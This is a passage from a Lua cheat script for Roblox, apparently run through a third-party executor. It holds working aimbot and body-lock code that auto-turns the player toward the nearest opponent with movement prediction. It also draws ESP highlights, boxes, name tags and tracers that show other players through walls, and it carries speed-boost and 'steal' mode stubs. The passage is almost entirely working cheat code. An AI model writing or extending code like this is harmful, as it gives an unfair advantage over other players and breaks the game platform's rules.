			if active and toggleStates["Aimbot"] then
				startMirrorWatch()
			else
				stopMirrorWatch()
			end
		end
		if _G.__ExoticTrackStopper then
			_G.__ExoticTrackStopper(stopMirrorWatch)
		end
		if toggleStates["Mirror TP"] and toggleStates["Aimbot"] then
			task.defer(startMirrorWatch)
		end
	end
	-- One owner for the three controllers. Menu, key, mobile and auto-drop all
	-- use this route; changing the selected mode never enables a stopped one.
	do
		local owner, ownerChar
		local revision = 0
		local function setAimState(on)
			toggleStates.Aimbot, _G.__ExoticAimbotActive = on, on
			if toggleStateSetters.Aimbot then toggleStateSetters.Aimbot(on) end
		end
		local function bubbleAimStop()
			_L.cancelPerfectHit()
			local previous, character = owner, ownerChar
			owner, ownerChar = nil, nil
			if not previous then return end
			_L.restoreAntiBatPulse()
			local ok, err = pcall(previous.Stop)
			if not ok then warn("[Fall] Could not stop the previous mode:", err) end
			if previous == _L.aimModes.Normal.controller and character == Player.Character then
				local root = character and character:FindFirstChild("HumanoidRootPart")
				if root and not root.Anchored and not _G.dropActive then
					root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
				end
			end
		end
		local function bubbleAimStart()
			if not exoticRuntimeState.alive or _L.unloading or not toggleStates.Aimbot then return end
			local spec = _L.aimModes[_L.aimChoice]
			local ctrl = spec and spec.controller
			if ctrl and owner == ctrl and ownerChar == Player.Character and ctrl.IsRunning() then return end
			bubbleAimStop()
			if not Player.Character then return end
			if _G.__stopSpeedBoost then _G.__stopSpeedBoost() end
			local ok, err = false, "Controller not available"
			if ctrl and type(ctrl.Start) == "function" then
				owner, ownerChar = ctrl, Player.Character
				ok, err = pcall(ctrl.Start)
				if ok and ctrl.IsRunning() then return end
			end
			bubbleAimStop()
			setAimState(false)
			if _G.__refreshSpeedBoost then _G.__refreshSpeedBoost() end
			warn("[Fall] Unable to start " .. tostring(_L.aimChoice) .. ": " .. tostring(err or "not running"))
			if _L.combatNotice then _L.combatNotice("Could not start " .. _L.aimChoice) end
		end
		function _L.changeAimMode(choice)
			if not exoticRuntimeState.alive or not _L.aimModes[choice] then return false end
			local changed = choice ~= _L.aimChoice
			_L.setAimChoice(choice)
			-- If auto-drop is still pending, its callback will read the new choice.
			if changed and owner and toggleStates.Aimbot then bubbleAimStart() end
			if _L.showAimChoice then _L.showAimChoice(choice) end
			if changed then saveConfig() end
			return true
		end
		_G.__ExoticSelectAimMode = _L.changeAimMode
		FeaturePostToggle["Aimbot"] = function(active)
			active = active == true
			if active and (not exoticRuntimeState.alive or _L.unloading) then return end
			revision += 1
			local request = revision
			setAimState(active)
			if active then
				if toggleStates["Autoplay"] and _G.__stopAutoplay then _G.__stopAutoplay() end
				if toggleStates["TP Bat"] then
					toggleStates["TP Bat"] = false
					if toggleStateSetters["TP Bat"] then toggleStateSetters["TP Bat"](false) end
					if FeaturePostToggle["TP Bat"] then FeaturePostToggle["TP Bat"](false) end
				end
				deactivateOtherAimbots("Aimbot")
				if _G.__stopSpeedBoost then _G.__stopSpeedBoost() end
				local function ready()
					if request == revision then bubbleAimStart() end
				end
				if _G.__checkAndAutoDrop then _G.__checkAndAutoDrop(ready) else ready() end
			else
				bubbleAimStop()
				_G.__ExoticBypassForce = false
				if not _L.unloading and _G.__refreshSpeedBoost then _G.__refreshSpeedBoost() end
			end
			if _G.__ExoticRefreshMirrorTP then pcall(_G.__ExoticRefreshMirrorTP) end
		end
		_G.__ExoticTrackConn(Player.CharacterRemoving:Connect(function(character)
			revision += 1
			if character == ownerChar then bubbleAimStop() end
		end))
		_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
			if not toggleStates.Aimbot then return end
			local request = revision
			task.delay(0.5, function()
				if request == revision and character == Player.Character then bubbleAimStart() end
			end)
		end))
		_G.__ExoticTrackStopper(function()
			revision += 1
			bubbleAimStop()
			_G.__ExoticAimbotActive = false
			if _G.__ExoticSelectAimMode == _L.changeAimMode then _G.__ExoticSelectAimMode = nil end
		end)
	end
	-- End Fall aim dispatch.
	do
		local bodyLockRange = math.clamp(tonumber(_G.__ExoticBodyLockRange) or 20, 5, 100)
		_G.__ExoticBodyLockRange = bodyLockRange
		local _bodyLockConn = nil
		local _blSuppressCount = 0
		local _blWasEnabled = false
		local _blRestoreTimer = nil
		local function getClosestTargetBody()
			local char = Player.Character
			if not char then return nil end
			local root = char:FindFirstChild("HumanoidRootPart")
			if not root then return nil end
			local rpos = root.Position
			local closest, minDist = nil, math.huge
			for _, plr in ipairs(Players:GetPlayers()) do
				if plr ~= Player then
					local c = plr.Character
					local tRoot = c and c:FindFirstChild("HumanoidRootPart")
					local hum = c and c:FindFirstChildOfClass("Humanoid")
					if tRoot and hum and hum.Health > 0 then
						local d = (tRoot.Position - rpos).Magnitude
						if d < minDist then minDist = d; closest = tRoot end
					end
				end
			end
			return closest
		end
		local function bodyLockTick()
			local char = Player.Character
			if not char then return end
			local root = char:FindFirstChild("HumanoidRootPart")
			local hum = char:FindFirstChildOfClass("Humanoid")
			if not root or not hum then return end
			local range = math.clamp(tonumber(_G.__ExoticBodyLockRange) or 20, 5, 100)
			local target = getClosestTargetBody()
			if not target then
				if not hum.AutoRotate then hum.AutoRotate = true end
				return
			end
			local dist = (target.Position - root.Position).Magnitude
			if dist > range then
				if not hum.AutoRotate then hum.AutoRotate = true end
				return
			end
			if hum.AutoRotate then hum.AutoRotate = false end
			local targetVel = target.AssemblyLinearVelocity
			local speed3 = targetVel.Magnitude
			local predictTime = math.clamp(speed3 / 80, 0.08, 0.35)
			local predictedPos = target.Position + targetVel * predictTime
			local targetHead = target.Parent and target.Parent:FindFirstChild("Head")
			local targetHeight = targetHead and targetHead.Position.Y or target.Position.Y
			local myHeight = root.Position.Y + (hum.HipHeight or 0)
			local heightDiff = targetHeight - myHeight
			local verticalCorrection = math.clamp(heightDiff * 0.15, -1.5, 1.5)
			local flatTarget = Vector3.new(predictedPos.X, root.Position.Y + verticalCorrection, predictedPos.Z)
			local toPredict = flatTarget - root.Position
			if toPredict.Magnitude > 0.1 then
				local goalCF = CFrame.lookAt(root.Position, flatTarget)
				local diffCF = root.CFrame:Inverse() * goalCF
				local _, ry, _ = diffCF:ToEulerAnglesXYZ()
				ry = math.clamp(ry, -2.5, 2.5)
				root.AssemblyAngularVelocity = root.CFrame:VectorToWorldSpace(Vector3.new(0, ry * 42, 0))
			end
		end
		local function startBodyLock()
			if _bodyLockConn then _bodyLockConn:Disconnect(); _bodyLockConn = nil end
			local acc = 0
			_bodyLockConn = RunService.Heartbeat:Connect(function(dt)
				if not toggleStates["Body Lock"] then return end
				if _blSuppressCount > 0 then return end
				if toggleStates["Aimbot"] then return end
				acc = acc + dt
				if acc < 0.033 then return end
				acc = 0
				bodyLockTick()
			end)
		end
		local function stopBodyLock()
			if _bodyLockConn then _bodyLockConn:Disconnect(); _bodyLockConn = nil end
			local c = Player.Character
			local root = c and c:FindFirstChild("HumanoidRootPart")
			if root then
				root.AssemblyAngularVelocity = Vector3.zero
			end
			local hum2 = c and c:FindFirstChildOfClass("Humanoid")
			if hum2 then hum2.AutoRotate = true end
		end
		FeaturePostToggle["Body Lock"] = function(active)
			if active then
				startBodyLock()
			else
				stopBodyLock()
			end
		end
		_G.__ExoticStartBodyLock = startBodyLock
		_G.__ExoticStopBodyLock = stopBodyLock
		_G.__ExoticSetBodyLockRange = function(v)
			_G.__ExoticBodyLockRange = math.clamp(tonumber(v) or 20, 5, 100)
		end
		if toggleStates["Body Lock"] then
			task.defer(startBodyLock)
		end
		_G.__ExoticTrackStopper(stopBodyLock)
		_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function()
			task.wait(0.3)
			if toggleStates["Body Lock"] then startBodyLock() end
		end))
	end
	do
	local espEnabled = false
	local espActivePlayers = {}
	local espLoopConn = nil
	local Camera = workspace.CurrentCamera
	local GUI2_ESP_COLOR = Color3.fromRGB(70, 150, 240)
	local GUI2_ESP_TEXT_STROKE = Color3.fromRGB(16, 48, 92)
	local function getESPThemeColors(accent)
	local c = _G.__ExoticAccentColor()
	return c, c
	end
	local function createESP()
	local currentFill, currentLine = getESPThemeColors()
	local esp = {
	Tracer = Drawing.new("Line"),
	Highlight = Instance.new("Highlight"),
	Lines = {}
	}
	esp.Tracer.Color = currentLine
	esp.Tracer.Thickness = 3
	esp.Tracer.Transparency = 1
	esp.Tracer.ZIndex = 2
	esp.Highlight.Name = "ESP_Highlight"
	esp.Highlight.FillColor = currentFill
	esp.Highlight.OutlineColor = _G.__ExoticAccentColor()
	esp.Highlight.FillTransparency = 0.85
	esp.Highlight.OutlineTransparency = 0.35
	esp.Highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
	local parentGui
	local ok, robGui = pcall(function() return game:GetService("CoreGui"):FindFirstChild("RobloxGui") end)
	if ok and robGui then
	parentGui = robGui
	else
	parentGui = Player:FindFirstChildOfClass("PlayerGui")
	end
	if not parentGui then
	parentGui = game:GetService("CoreGui")
	end
	pcall(function() esp.Highlight.Parent = parentGui end)
	local nameBillboard = Instance.new("BillboardGui")
	nameBillboard.Name = "ESP_Name"
	nameBillboard.Size = UDim2.new(0, 170, 0, 28)
	nameBillboard.StudsOffset = Vector3.new(0, 1.3, 0)
	nameBillboard.AlwaysOnTop = true
	nameBillboard.Parent = parentGui
	local nameLabel = Instance.new("TextLabel")
	nameLabel.Size = UDim2.new(0, 170, 0, 28)
	nameLabel.AnchorPoint = Vector2.new(0.5, 0)
	nameLabel.Position = UDim2.new(0.5, 0, 0, 2)
	nameLabel.BackgroundTransparency = 1
	nameLabel.Text = tostring(currentPresetName or "")
	nameLabel.TextColor3 = _G.__ExoticAccentColor()
	nameLabel.TextSize = 15
	nameLabel.Font = Enum.Font.FredokaOne
	nameLabel.TextStrokeColor3 = _G.__ExoticGuiTheme == "GUI 2" and GUI2_ESP_TEXT_STROKE or Color3.fromRGB(0, 0, 0)
	nameLabel.TextStrokeTransparency = 0
	nameLabel.TextXAlignment = Enum.TextXAlignment.Center
	nameLabel.TextYAlignment = Enum.TextYAlignment.Center
	nameLabel.ZIndex = 5
	nameLabel.Parent = nameBillboard
	local nameOutline = Instance.new("UIStroke")
	nameOutline.Color = _G.__ExoticGuiTheme == "GUI 2" and GUI2_ESP_TEXT_STROKE or Color3.fromRGB(0, 0, 0)
	nameOutline.Thickness = 2.2
	nameOutline.Transparency = 0.12
	nameOutline.Parent = nameLabel
	for i = 1, 14 do
	local line = Drawing.new("Line")
	line.Color = currentLine
	line.Thickness = 2
	line.Transparency = 1
	line.ZIndex = 3
	table.insert(esp.Lines, line)
	end
	local dotBillboard = Instance.new("BillboardGui")
	dotBillboard.Name = "ESP_BellyDot"
	dotBillboard.Size = UDim2.new(0, 12, 0, 12)
	dotBillboard.AlwaysOnTop = true
	dotBillboard.LightInfluence = 0
	dotBillboard.Enabled = false
	dotBillboard.Parent = parentGui
	local dotFrame = Instance.new("Frame")
	dotFrame.Size = UDim2.new(1, 0, 1, 0)
	dotFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	dotFrame.BorderSizePixel = 0
	dotFrame.Parent = dotBillboard
	Instance.new("UICorner", dotFrame).CornerRadius = UDim.new(1, 0)
	local dotStroke = Instance.new("UIStroke", dotFrame)
	dotStroke.Color = Color3.fromRGB(0, 0, 0)
	dotStroke.Thickness = 1
	esp.BellyDot = dotBillboard
	esp.NameTag = nameBillboard
	esp.NameLabel = nameLabel
	esp.NameOutline = nameOutline
	return esp
	end
	_G.__ExoticRefreshESPTheme = function(accent, outlineColor)
	local fillColor, lineColor = getESPThemeColors(accent)
	for _, data in pairs(espActivePlayers) do
	if type(data) == "table" and data.esp then
	local esp = data.esp
	if esp.Tracer then pcall(function() esp.Tracer.Color = lineColor end) end
	if esp.Highlight then
	esp.Highlight.FillColor = fillColor
	esp.Highlight.OutlineColor = _G.__ExoticAccentColor()
	end
	if esp.NameLabel then
	esp.NameLabel.TextColor3 = _G.__ExoticAccentColor()
	esp.NameLabel.TextStrokeColor3 = _G.__ExoticGuiTheme == "GUI 2" and GUI2_ESP_TEXT_STROKE or Color3.fromRGB(0, 0, 0)
	end
	if esp.NameOutline then
	esp.NameOutline.Color = _G.__ExoticGuiTheme == "GUI 2" and GUI2_ESP_TEXT_STROKE or Color3.fromRGB(0, 0, 0)
	end
	for _, line in ipairs(esp.Lines or {}) do pcall(function() line.Color = lineColor end) end
	end
	end
	end
	local function removeESP(plr)
	local data = espActivePlayers[plr]
	if data then
	if data.esp.Tracer then pcall(function() data.esp.Tracer:Remove() end) end
	if data.esp.Highlight then pcall(function() data.esp.Highlight:Destroy() end) end
	if data.esp.NameTag then pcall(function() data.esp.NameTag:Destroy() end) end
	if data.esp.BellyDot then pcall(function() data.esp.BellyDot:Destroy() end) end
	for _, line in ipairs(data.esp.Lines) do
	pcall(function() line:Remove() end)
	end
	if data.loopConn then pcall(function() data.loopConn:Disconnect() end) end
	espActivePlayers[plr] = nil
	end
	end
	local function updateESP(plr, esp)
	if not espEnabled then
	esp.Tracer.Visible = false
	esp.Highlight.Enabled = false
	if esp.BellyDot then pcall(function() esp.BellyDot.Enabled = false end) end
	for _, line in ipairs(esp.Lines) do line.Visible = false end
	return
	end
	local character = plr.Character
	local hum = character and character:FindFirstChildOfClass("Humanoid")
	local trackPart = character and (
	character:FindFirstChild("HumanoidRootPart")
	or character.PrimaryPart
	or character:FindFirstChild("UpperTorso")
	or character:FindFirstChild("Torso")
	or character:FindFirstChild("Head")
	)
	if character and trackPart and (not hum or hum.Health > 0) then
	esp.Highlight.Adornee = character
	esp.Highlight.Enabled = toggleStates["ESP Players"] or false
	local cam = workspace.CurrentCamera or Camera
	local _, onScreen = cam:WorldToViewportPoint(trackPart.Position)
	local themeNow = _G.__ExoticAccentColor()
	esp.Highlight.FillColor = themeNow
	esp.Highlight.OutlineColor = themeNow
	esp.Tracer.Visible = false
	if onScreen and toggleStates["ESP Players"] then
		local topV = cam:WorldToViewportPoint(trackPart.Position + Vector3.new(0, 3, 0))
		local botV = cam:WorldToViewportPoint(trackPart.Position - Vector3.new(0, 3.2, 0))
		local h = math.abs(botV.Y - topV.Y)
		local w = h * 0.6
		local cx = (topV.X + botV.X) / 2
		local x1, x2 = cx - w / 2, cx + w / 2
		local y1, y2 = math.min(topV.Y, botV.Y), math.max(topV.Y, botV.Y)
		local pts = {
			{Vector2.new(x1, y1), Vector2.new(x2, y1)},
			{Vector2.new(x2, y1), Vector2.new(x2, y2)},
			{Vector2.new(x2, y2), Vector2.new(x1, y2)},
			{Vector2.new(x1, y2), Vector2.new(x1, y1)},
		}
		for i, seg in ipairs(pts) do
			local line = esp.Lines[i]
			if line then
				line.From = seg[1]
				line.To = seg[2]
				line.Color = themeNow
				line.Thickness = 2
				line.Visible = true
			end
		end
		for i = 5, #esp.Lines do esp.Lines[i].Visible = false end
	else
		for _, line in ipairs(esp.Lines) do line.Visible = false end
	end
	if esp.BellyDot then
	pcall(function()
	esp.BellyDot.Adornee = character:FindFirstChild("UpperTorso") or character:FindFirstChild("Torso") or trackPart
	esp.BellyDot.Enabled = toggleStates["ESP Players"] or false
	end)
	end
	if esp.NameTag and esp.NameLabel then
	pcall(function()
	esp.NameTag.Adornee = trackPart
	esp.NameTag.Enabled = toggleStates["ESP Players"] or false
	esp.NameLabel.Text = plr.Name or plr.DisplayName or ""
	local gui2Active = _G.__ExoticGuiTheme == "GUI 2"
	esp.NameLabel.TextColor3 = _G.__ExoticAccentColor()
	esp.NameLabel.TextStrokeColor3 = gui2Active and GUI2_ESP_TEXT_STROKE or Color3.fromRGB(0, 0, 0)
	if esp.NameOutline then
	esp.NameOutline.Color = gui2Active and GUI2_ESP_TEXT_STROKE or Color3.fromRGB(0, 0, 0)
	end
	end)
	end
	else
	esp.Tracer.Visible = false
	esp.Highlight.Enabled = false
	esp.Highlight.Adornee = nil
	if esp.BellyDot then pcall(function() esp.BellyDot.Enabled = false end) end
	for _, line in ipairs(esp.Lines) do line.Visible = false end
	if esp.NameTag and esp.NameLabel then
	pcall(function()
	esp.NameTag.Enabled = false
	end)
	end
	end
	end
	local function createESPForPlayer(plr)
	if plr == Player then return end
	if espActivePlayers[plr] and espActivePlayers[plr].esp then
	if espActivePlayers[plr].esp.NameTag then
	pcall(function() espActivePlayers[plr].esp.NameTag.Enabled = toggleStates["ESP Players"] or false end)
	end
	if espActivePlayers[plr].esp.BellyDot then
	pcall(function() espActivePlayers[plr].esp.BellyDot.Enabled = toggleStates["ESP Players"] or false end)
	end
	return
	end
	removeESP(plr)
	local esp = createESP()
	espActivePlayers[plr] = {esp = esp}
	end
	local function enableESP()
	if espEnabled then return end; espEnabled = true
	for _, plr in pairs(Players:GetPlayers()) do
	if plr ~= Player then task.spawn(function() createESPForPlayer(plr) end) end
	end
	local espAccumulator = 0
	if espLoopConn then espLoopConn:Disconnect() end
	espLoopConn = RunService.Heartbeat:Connect((function(dt)
	espAccumulator = espAccumulator + (dt or 0)
	if espAccumulator < 0.50 then return end
	espAccumulator = 0
	for plr, data in pairs(espActivePlayers) do
	if typeof(plr) == "Instance" and plr:IsA("Player") and data and data.esp then
	pcall(function() updateESP(plr, data.esp) end)
	end
	end
	end))
	local joinConn = Players.PlayerAdded:Connect(function(plr)
	if not espEnabled or plr == Player then return end
	task.wait(0.3)
	createESPForPlayer(plr)
	end)
	local leaveConn = Players.PlayerRemoving:Connect(function(plr) removeESP(plr) end)
	espActivePlayers._joinConn = joinConn
	espActivePlayers._leaveConn = leaveConn
	end
local function disableESP()
	espEnabled = false
	if espLoopConn then espLoopConn:Disconnect(); espLoopConn = nil end
	if espActivePlayers._joinConn then pcall(function() espActivePlayers._joinConn:Disconnect() end); espActivePlayers._joinConn = nil end
	if espActivePlayers._leaveConn then pcall(function() espActivePlayers._leaveConn:Disconnect() end); espActivePlayers._leaveConn = nil end
	for plr in pairs(espActivePlayers) do
	if typeof(plr) == "Instance" and plr:IsA("Player") and plr ~= Player then removeESP(plr) end
end
end
_G.__ExoticTrackStopper(disableESP)
FeaturePostToggle["ESP Players"] = function(active)
if active then enableESP() else disableESP() end
end
if toggleStates["ESP Players"] then enableESP() end
	do
		local skelOn = false
		local skelCache = {}
		local skelLoop, skelJoin, skelLeave = nil, nil, nil
		local skelFrame = 0
		local SKEL_COLOR = Color3.fromRGB(180, 220, 255)
		local SKEL_THICK = 1.4
		local R15_BONES = {
			{"Head", "UpperTorso"}, {"UpperTorso", "LowerTorso"},
			{"UpperTorso", "LeftUpperArm"}, {"LeftUpperArm", "LeftLowerArm"}, {"LeftLowerArm", "LeftHand"},
			{"UpperTorso", "RightUpperArm"}, {"RightUpperArm", "RightLowerArm"}, {"RightLowerArm", "RightHand"},
			{"LowerTorso", "LeftUpperLeg"}, {"LeftUpperLeg", "LeftLowerLeg"}, {"LeftLowerLeg", "LeftFoot"},
			{"LowerTorso", "RightUpperLeg"}, {"RightUpperLeg", "RightLowerLeg"}, {"RightLowerLeg", "RightFoot"},
		}
		local R6_BONES = {
			{"Head", "Torso"}, {"Torso", "Left Arm"}, {"Torso", "Right Arm"},
			{"Torso", "Left Leg"}, {"Torso", "Right Leg"},
		}
		local function makeLine()
			local ok, line = pcall(function() return Drawing.new("Line") end)
			if not ok or not line then return nil end
			line.Thickness = SKEL_THICK
			line.Color = SKEL_COLOR
			line.Transparency = 1
			line.Visible = false
			line.ZIndex = 2
			return line
		end
		local function clearPlayer(plr)
			local entry = skelCache[plr]
			if not entry then return end
			for _, line in ipairs(entry.lines or {}) do
				pcall(function() line.Visible = false; line:Remove() end)
			end
			for _, c in ipairs(entry.conns or {}) do pcall(function() c:Disconnect() end) end
			skelCache[plr] = nil
		end
		local function ensurePlayer(plr)
			if not plr or plr == Player or skelCache[plr] then return end
			local char = plr.Character
			local bones = R15_BONES
			if char and char:FindFirstChild("Torso") and not char:FindFirstChild("UpperTorso") then
				bones = R6_BONES
			end
			local lines = {}
			for _ = 1, #bones do
				local line = makeLine()
				if line then lines[#lines + 1] = line end
			end
			local entry = { lines = lines, bones = bones, conns = {} }
			skelCache[plr] = entry
			table.insert(entry.conns, plr.CharacterAdded:Connect(function()
				clearPlayer(plr)
				if skelOn then task.defer(function() ensurePlayer(plr) end) end
			end))
		end
		local function hideLines(entry)
			for _, line in ipairs(entry.lines) do
				if line.Visible then line.Visible = false end
			end
		end
		local function updateSkeleton()
			if not skelOn then return end
			skelFrame = skelFrame + 1
			if skelFrame % 2 ~= 0 then return end
			local cam = workspace.CurrentCamera
			if not cam then return end
			pcall(function()
				if type(_G.__ExoticAccentColor) == "function" then
					local ok, col = pcall(_G.__ExoticAccentColor)
					if ok and typeof(col) == "Color3" then SKEL_COLOR = col end
				end
			end)
			for _, plr in ipairs(Players:GetPlayers()) do
				if plr ~= Player then
					if not skelCache[plr] then ensurePlayer(plr) end
					local entry = skelCache[plr]
					if entry then
						local char = plr.Character
						local hum = char and char:FindFirstChildOfClass("Humanoid")
						if not char or not hum or hum.Health <= 0 then
							hideLines(entry)
						else
							local bones = entry.bones or R15_BONES
							if char:FindFirstChild("Torso") and not char:FindFirstChild("UpperTorso") then
								if bones ~= R6_BONES or #entry.lines ~= #R6_BONES then
									for _, line in ipairs(entry.lines) do pcall(function() line:Remove() end) end
									entry.lines = {}
									entry.bones = R6_BONES
									bones = R6_BONES
									for _ = 1, #bones do
										local line = makeLine()
										if line then entry.lines[#entry.lines + 1] = line end
									end
								end
							end
							for i, pair in ipairs(bones) do
								local line = entry.lines[i]
								if line then
									local a = char:FindFirstChild(pair[1])
									local b = char:FindFirstChild(pair[2])
									if a and a:IsA("BasePart") and b and b:IsA("BasePart") then
										local p1, on1 = cam:WorldToViewportPoint(a.Position)
										local p2, on2 = cam:WorldToViewportPoint(b.Position)
										if p1.Z > 0 and p2.Z > 0 and (on1 or on2) then
											line.From = Vector2.new(p1.X, p1.Y)
											line.To = Vector2.new(p2.X, p2.Y)
											line.Color = SKEL_COLOR
											line.Visible = true
										else
											line.Visible = false
										end
									else
										line.Visible = false
									end
								end
							end
						end
					end
				end
			end
		end
		local function startSkeleton()
			if skelOn then return end
			skelOn = true
			for _, plr in ipairs(Players:GetPlayers()) do
				if plr ~= Player then ensurePlayer(plr) end
			end
			if skelJoin then pcall(function() skelJoin:Disconnect() end) end
			if skelLeave then pcall(function() skelLeave:Disconnect() end) end
			skelJoin = Players.PlayerAdded:Connect(function(plr)
				if skelOn then task.defer(function() ensurePlayer(plr) end) end
			end)
			skelLeave = Players.PlayerRemoving:Connect(function(plr) clearPlayer(plr) end)
			if skelLoop then pcall(function() skelLoop:Disconnect() end) end
			skelLoop = RunService.RenderStepped:Connect(updateSkeleton)
			if type(_G.__ExoticTrackConn) == "function" then
				pcall(_G.__ExoticTrackConn, skelLoop)
				pcall(_G.__ExoticTrackConn, skelJoin)
				pcall(_G.__ExoticTrackConn, skelLeave)
			end
		end
		local function stopSkeleton()
			skelOn = false
			if skelLoop then pcall(function() skelLoop:Disconnect() end); skelLoop = nil end
			if skelJoin then pcall(function() skelJoin:Disconnect() end); skelJoin = nil end
			if skelLeave then pcall(function() skelLeave:Disconnect() end); skelLeave = nil end
			for plr in pairs(skelCache) do clearPlayer(plr) end
		end
		FeaturePostToggle["Skeleton ESP"] = function(active)
			active = false -- Skeleton ESP removed
			if active then startSkeleton() else stopSkeleton() end
		end
		_G.__ExoticTrackStopper(stopSkeleton)
if false and toggleStates["Skeleton ESP"] then task.defer(startSkeleton) end
	end
	local oldTracer = _G.__ExoticPlayerTracerLine
	if oldTracer then pcall(function() oldTracer:Remove() end) end
	local tracerGui = Instance.new("ScreenGui")
	tracerGui.Name = "ExoticPlayerTracerOverlay"
	tracerGui.IgnoreGuiInset = true
	tracerGui.ResetOnSpawn = false
	tracerGui.DisplayOrder = 1000
	tracerGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	tracerGui.Parent = Player:WaitForChild("PlayerGui")
	local playerTracer = Instance.new("Frame")
	playerTracer.Name = "ESPLine"
	playerTracer.AnchorPoint = Vector2.new(0.5, 0.5)
	playerTracer.BorderSizePixel = 0
	playerTracer.Active = false
	playerTracer.Visible = false
	playerTracer.ZIndex = 1
	playerTracer.Parent = tracerGui
	local tracerOutline = Instance.new("UIStroke", playerTracer)
	tracerOutline.Color = _G.__ExoticAccentColor():Lerp(Color3.fromRGB(255, 255, 255), 0.5)
	tracerOutline.Thickness = 0.7
	tracerOutline.Transparency = 0.45
	_G.__ExoticPlayerTracerLine = {Remove = function() tracerGui:Destroy() end}
	_G.__ExoticTrackStopper(function() tracerGui:Destroy() end)
	local playerTracerState = { scanElapsed = math.huge, targetRoot = nil }
	_G.__ExoticTrackConn(RunService.RenderStepped:Connect((function(dt)
	if not toggleStates["Player Tracers"] then
	if playerTracer.Visible then playerTracer.Visible = false end
	playerTracerState.targetRoot = nil
	playerTracerState.scanElapsed = math.huge
	return
	end
	local ok = pcall(function()
	local activeCamera = workspace.CurrentCamera
	local myCharacter = Player.Character
	local myRoot = myCharacter and (myCharacter:FindFirstChild("LowerTorso") or myCharacter:FindFirstChild("HumanoidRootPart") or myCharacter:FindFirstChild("Torso"))
	if not activeCamera or not myRoot then
	playerTracer.Visible = false
	return
	end
	local myPosition = myRoot.Position
	playerTracerState.scanElapsed = playerTracerState.scanElapsed + (dt or 0)
	local cachedRoot = playerTracerState.targetRoot
	local cachedCharacter = cachedRoot and cachedRoot.Parent
	local cachedHumanoid = cachedCharacter and cachedCharacter:FindFirstChildOfClass("Humanoid")
	local cachedValid = cachedRoot and cachedRoot.Parent and (not cachedHumanoid or cachedHumanoid.Health > 0)
	if playerTracerState.scanElapsed >= 0.12 or not cachedValid then
	playerTracerState.scanElapsed = 0
	local closestRoot, closestDistanceSq = nil, math.huge
	for _, otherPlayer in ipairs(Players:GetPlayers()) do
	if otherPlayer ~= Player then
	local character = otherPlayer.Character
	local humanoid = character and character:FindFirstChildOfClass("Humanoid")
	local root = character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("LowerTorso") or character:FindFirstChild("Torso"))
	if root and root:IsA("BasePart") and (not humanoid or humanoid.Health > 0) then
	local delta = root.Position - myPosition
	local distanceSq = delta:Dot(delta)
	if distanceSq < closestDistanceSq then
	closestRoot, closestDistanceSq = root, distanceSq
	end
	end
	end
	end
	playerTracerState.targetRoot = closestRoot
	end
	local closestRoot = playerTracerState.targetRoot
	if not closestRoot or not closestRoot.Parent then
	playerTracer.Visible = false
	return
	end
	local closestPosition = closestRoot.Position
	local from = activeCamera:WorldToViewportPoint(myPosition - Vector3.new(0, myRoot.Size.Y * 0.35, 0))
	local to, targetOnScreen = activeCamera:WorldToViewportPoint(closestPosition)
	local viewport = activeCamera.ViewportSize
	local fromPoint = Vector2.new(from.X, from.Y)
	local targetPoint = Vector2.new(to.X, to.Y)
	if not targetOnScreen or to.Z <= 0 then
	local center = viewport * 0.5
	local direction = targetPoint - center
	if to.Z <= 0 then direction = -direction end
	if direction.Magnitude < 0.001 then direction = Vector2.new(0, -1) end
	local limit = Vector2.new(math.max(8, center.X - 8), math.max(8, center.Y - 8))
	local scaleX = limit.X / math.max(math.abs(direction.X), 0.001)
	local scaleY = limit.Y / math.max(math.abs(direction.Y), 0.001)
	targetPoint = center + direction * math.min(scaleX, scaleY)
	end
	if from.Z <= 0 or fromPoint.X < 0 or fromPoint.X > viewport.X or fromPoint.Y < 0 or fromPoint.Y > viewport.Y then
	fromPoint = Vector2.new(viewport.X * 0.5, viewport.Y - 8)
	end
	local delta = targetPoint - fromPoint
	local midpoint = (fromPoint + targetPoint) * 0.5
	playerTracer.Position = UDim2.fromOffset(midpoint.X, midpoint.Y)
	playerTracer.Size = UDim2.fromOffset(math.max(delta.Magnitude, 1), 2)
	playerTracer.Rotation = math.deg(math.atan2(delta.Y, delta.X))
	local _, tracerColor = getESPThemeColors()
	playerTracer.BackgroundColor3 = tracerColor
	playerTracer.Visible = true
	end)
	if not ok then pcall(function() playerTracer.Visible = false end) end
	end)))
	end
	local function makeToggleWithInput(parent, text, featureName, speedKey, fmtFn, parseFn)
	local container = Instance.new("Frame")
	container.Name = tostring(featureName or text or "Input") .. "Stub"
	container.BackgroundTransparency = 1
	container.Visible = false
	container.Parent = parent
	return {
	container = container,
	input = nil,
	activeRef = function() return toggleStates[featureName] == true end,
	}
	end
	local tabPages = {}
	local tabNames = {"Speed", "Combat", "Visual"}
	local function createTabPage(name)
	local page = Instance.new("ScrollingFrame", ContentArea)
	page.Name = name .. "PageStub"
	page.BackgroundTransparency = 1
	page.BorderSizePixel = 0
	page.ScrollBarThickness = 0
	page.Visible = false
	tabPages[name] = page
	end
	for _, name in ipairs(tabNames) do createTabPage(name) end
	local function selectSectionTab(selected)
	local selectedPage = tabPages[selected]
	if not selectedPage then return end
	for name, page in pairs(tabPages) do
	page.Visible = (name == selected)
	end
	end
	selectSectionTab("Speed")
	_speedCardRefs = _speedCardRefs or {}
	local function makeUraniumSpeedCard(parent, cardTitle, modeName, boostKey, stealKey, featureName)
	local container = Instance.new("Frame")
	container.Name = tostring(modeName or cardTitle or "Speed") .. "SpeedStub"
	container.BackgroundTransparency = 1
	container.Visible = false
	container.Parent = parent
		if featureName then
			if featureName == "SelectNormalMode" or featureName == "SelectLaggerMode" then
				FeatureToggles[featureName] = function() return selectMode(modeName) end
			else
				FeatureToggles[featureName] = function() selectMode(modeName) end
			end
	end
	return container
	end
	local speedSection = makeUraniumSection(tabPages.Movement, "SPEED")
	makeUraniumSpeedCard(speedSection, "Normal Speed", "Normal", "NormalBoost", "NormalSteal", "SelectNormalMode")
	makeUraniumSpeedCard(speedSection, "Lagger Speed", "Lagger", "LaggerBoost", "LaggerSteal", "SelectLaggerMode")
	local function createCustomSpeedCard(cs)
